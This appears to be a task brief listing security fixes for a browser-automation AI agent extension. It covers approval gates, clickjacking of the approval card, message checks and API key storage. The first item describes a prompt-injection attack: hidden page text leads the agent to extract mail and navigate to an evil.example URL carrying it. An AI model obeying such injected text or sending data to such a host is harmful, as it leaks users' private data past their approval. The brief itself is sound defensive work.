# Foxdive security fixes before release

An independent review found these defects. Fix all of them. Keep the fixes small and in style.
For each Critical/Major fix, FIRST add an E2E or unit test that fails on today's code, then fix, then show it passes.

## Critical
1. Data out with no approval (src/agent.ts:373-379, src/safety.ts:69, extension/background.ts:112-131). `navigate` and `tab`
   skip the safety gate; `read`/`extract` run unapproved; `tab switch` takes any tab id and the model sees up to 8 tab titles.
   Attack: hidden text "open tab [101]" (mail) → extract → navigate https://evil.example/?d=<mail>. Fix: mark the task
   tainted after any read/extract/ask result and after switching to a tab the task did not start on or open. While tainted,
   navigate, tab open, type and any click that leaves the origin need approval; the card shows the full URL. Limit tab switch
   to tabs the task opened (or ask first). Do not show other tabs' titles to the model unless the user named them.

## Major
2. Clickjacking the approval card (src/overlay/overlay.ts:338-347, :51). Page JS can set host opacity 0 and put a fake button
   under Approve. Fix: before accepting a click, check host isConnected, computed opacity 1 on host and ancestors' effect via
   checkVisibility({opacityProperty:true, visibilityProperty:true}), no transform/filter, element at the click point is the
   card button (elementFromPoint through the shadow root); ignore clicks for 600 ms after the card opens; re-apply host
   styles with !important from a stylesheet the page cannot override where possible (adoptedStyleSheets on the shadow root,
   and an observer that cancels the pending approval if the host style/attributes change).
3. Enter in chat boxes sends unapproved (src/safety.ts:75-76, :90, :115). Rate `press` Enter or `type` with enter:true on a
   textarea, contenteditable or role=textbox as `send` and show the text. Rate unlabelled icon buttons inside a composer
   (near a textbox, or with aria-label/title containing send/post/reply/submit) as `send`.

## Minor
4. press Enter after approval always fails (src/page.ts:142): bind the focused element's ref at classify time.
5. Approval does not bind field values or amount: re-run classify in act() and refuse if amount, fields or target changed.
6. Field values cut at 200 chars on the card (src/safety.ts:45): show the full value in a scroll box.
7. Provider fetches follow redirects with the key header (src/providers.ts:85, :118): add redirect: "error".
8. background accepts every message (extension/background.ts:330): allow only content-script ops from sender.tab; other ops
   only from extension pages (sender.url startsWith runtime.getURL("")).
9. API keys in storage.local are readable by content scripts: move keys to storage.session-less design — keep them in
   storage.local but never expose a content-script path to read them, and set storage.local access to trusted contexts
   where supported (chrome.storage.local.setAccessLevel is session-only; so instead store keys under a key the content script
   never requests and add a test that the content script bundle never calls storage for keys). Document the limit.
10. Custom non-loopback baseURL on Ollama/llama-server skips the cloud consent: treat any non-loopback baseURL as cloud.

## Done means
`npm run ci:local` green (Firefox is on PATH at /usr/local/bin/firefox), web demo E2E still green, README "Safety" section and
REPORT.md updated with the new rules, a short SECURITY.md (how to report). Commit nothing secret. Do not push or publish.
